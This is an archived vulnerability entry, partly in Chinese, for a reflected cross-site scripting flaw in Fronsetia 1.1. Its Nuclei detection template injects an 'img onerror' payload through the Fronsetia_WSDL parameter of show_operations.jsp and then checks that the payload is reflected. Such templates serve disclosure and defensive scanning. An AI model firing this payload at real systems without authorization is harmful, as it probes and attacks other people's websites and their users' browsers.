---
title: 'fronsetiav-xss: Fronsetiav1.1 - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: fronsetiav1.1
product: Fronsetiav
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/fronsetiav-xss.yaml
biupoc_url: https://poc.biu.life/ti/E4AqmAibv5kp1fIe6-EdlGuvk6F2a9X7OVQqPbFkOXiNgG3O9rliTUq2fDkWq1gCE9QP3PFejtpcqywOc9glV_uoGt8
references:
- https://seclists.org/fulldisclosure/2024/Nov/10
- https://seclists.org/fulldisclosure/2024/Nov/
- https://seclists.org/fulldisclosure/2024/Nov/date.html
---

# fronsetiav-xss: Fronsetiav1.1 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/E4AqmAibv5kp1fIe6-EdlGuvk6F2a9X7OVQqPbFkOXiNgG3O9rliTUq2fDkWq1gCE9QP3PFejtpcqywOc9glV_uoGt8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Fronsetiav
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The fronsetiav1.1 application is vulnerable to a Reflected XSS attack through the show_operations.jsp endpoint. An attacker can inject malicious scripts via the WSDL Location input, which is executed in the victim's browser due to improper input sanitization. This allows attackers to execute arbitrary JavaScript, potentially stealing sensitive data or performing phishing attacks..

## PoC

```yaml
id: fronsetiav-xss

info:
  name: Fronsetiav1.1 - Cross-Site Scripting
  author: s4e-io
  severity: high
  description: |
    The fronsetiav1.1 application is vulnerable to a Reflected XSS attack through the show_operations.jsp endpoint. An attacker can inject malicious scripts via the WSDL Location input, which is executed in the victim's browser due to improper input sanitization. This allows attackers to execute arbitrary JavaScript, potentially stealing sensitive data or performing phishing attacks..
  reference:
    - https://seclists.org/fulldisclosure/2024/Nov/10
    - https://packetstormsecurity.com/files/182764/fronsetia-1.1-Cross-Site-Scripting.html
    - https://msecureltd.blogspot.com/2024/11/friday-fun-pentest-series-14-reflected.html
  classification:
    cwe-id: CWE-79,CWE-83
  metadata:
    max-request: 1
    vendor: fronsetiav1.1
    product: fronsetiav1.1
  tags: xss,fronsetia,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/show_operations.jsp?Fronsetia_WSDL=%22%3E%3Cimg%2Bsrc%3Dx%20onerror%3Dalert(document.domain)%3E"

    matchers:
      - type: dsl
        dsl:
          - 'contains(body, "\"><img src=x onerror=alert(document.domain)> </title>")'
          - 'contains(content_type, "text/html")'
          - 'status_code == 200'
        condition: and
# digest: 4a0a00473045022100b3e07cc62f3e651d8c417b90791e083db0db3d1792ad5a84d6f108aac0851a55022006d8270908bc667961bc425830690709b436050a883d0a06dab9a55625b788ea:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_fronsetiav-xss-fronsetiav1-1-cross-site-scripting.yaml`](../../pocs/2025/2025_fronsetiav-xss-fronsetiav1-1-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/fronsetiav-xss.yaml
- https://seclists.org/fulldisclosure/2024/Nov/10
- https://seclists.org/fulldisclosure/2024/Nov/
- https://seclists.org/fulldisclosure/2024/Nov/date.html
